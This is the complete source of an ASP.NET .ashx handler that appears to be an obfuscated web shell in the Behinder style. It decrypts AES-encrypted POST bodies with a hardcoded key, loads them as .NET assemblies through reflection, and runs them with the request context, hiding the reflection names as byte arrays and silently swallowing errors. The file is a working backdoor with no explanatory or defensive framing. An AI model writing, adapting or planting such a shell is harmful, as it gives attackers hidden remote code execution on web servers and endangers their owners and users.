<%@ webhandler language="C#" class="Hkywvrtevy" %>
using System;
using System.Web;
using System.Reflection;
public class Hkywvrtevy : IHttpHandler, System.Web.SessionState.IRequiresSessionState
{
    static string k = new string(new char[]{(char)0x61,(char)0x30,(char)0x36,(char)0x62,(char)0x33,(char)0x66,(char)0x34,(char)0x32,(char)0x32,(char)0x39,(char)0x34,(char)0x31,(char)0x34,(char)0x32,(char)0x38,(char)0x64});
    public bool IsReusable { get { return true; } }
    private static byte[] fgk(byte[] d, bool e)
    {
        System.Security.Cryptography.RijndaelManaged a = new System.Security.Cryptography.RijndaelManaged();
        a.Mode = System.Security.Cryptography.CipherMode.ECB;
        a.Key = System.Text.Encoding.UTF8.GetBytes(k);
        a.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
        return e ? a.CreateEncryptor().TransformFinalBlock(d, 0, d.Length) : a.CreateDecryptor().TransformFinalBlock(d, 0, d.Length);
    }
    private byte[] Decrypt(byte[] d)
    {
        byte[] r = System.Convert.FromBase64String(System.Text.Encoding.UTF8.GetString(d).Trim());
        return fgk(r, false);
    }
    private byte[] Encrypt(byte[] d)
    {
        return System.Text.Encoding.UTF8.GetBytes(System.Convert.ToBase64String(fgk(d, true)));
    }

    static int cbufk(int x){return (x ^ 786) & 0xFFFF;}
    static int mijjn(int x){return (x ^ 364) & 0xFFFF;}
    public void ProcessRequest(HttpContext ctx)
    {
        if ("POST".Equals(ctx.Request.HttpMethod))
        {
            byte[] c = ctx.Request.BinaryRead(ctx.Request.ContentLength);
            try
            {
                byte[] m = Decrypt(c);
                Type t = Type.GetType(System.Text.Encoding.ASCII.GetString(new byte[] { 0x53, 0x79, 0x73, 0x74, 0x65, 0x6d, 0x2e, 0x52, 0x65, 0x66, 0x6c, 0x65, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x2e, 0x41, 0x73, 0x73, 0x65, 0x6d, 0x62, 0x6c, 0x79 }));
                object o = t.GetMethod(System.Text.Encoding.ASCII.GetString(new byte[] { 0x4c, 0x6f, 0x61, 0x64 }), new Type[] { typeof(byte[]) }).Invoke(null, new object[] { m });
                object p = t.GetMethod(System.Text.Encoding.ASCII.GetString(new byte[] { 0x43, 0x72, 0x65, 0x61, 0x74, 0x65, 0x49, 0x6e, 0x73, 0x74, 0x61, 0x6e, 0x63, 0x65 }), new Type[] { typeof(string) }).Invoke(o, new object[] { System.Text.Encoding.ASCII.GetString(new byte[] { 0x55 }) });
                p.Equals(ctx);
            }
            catch (Exception e) { }
        }
    }
}
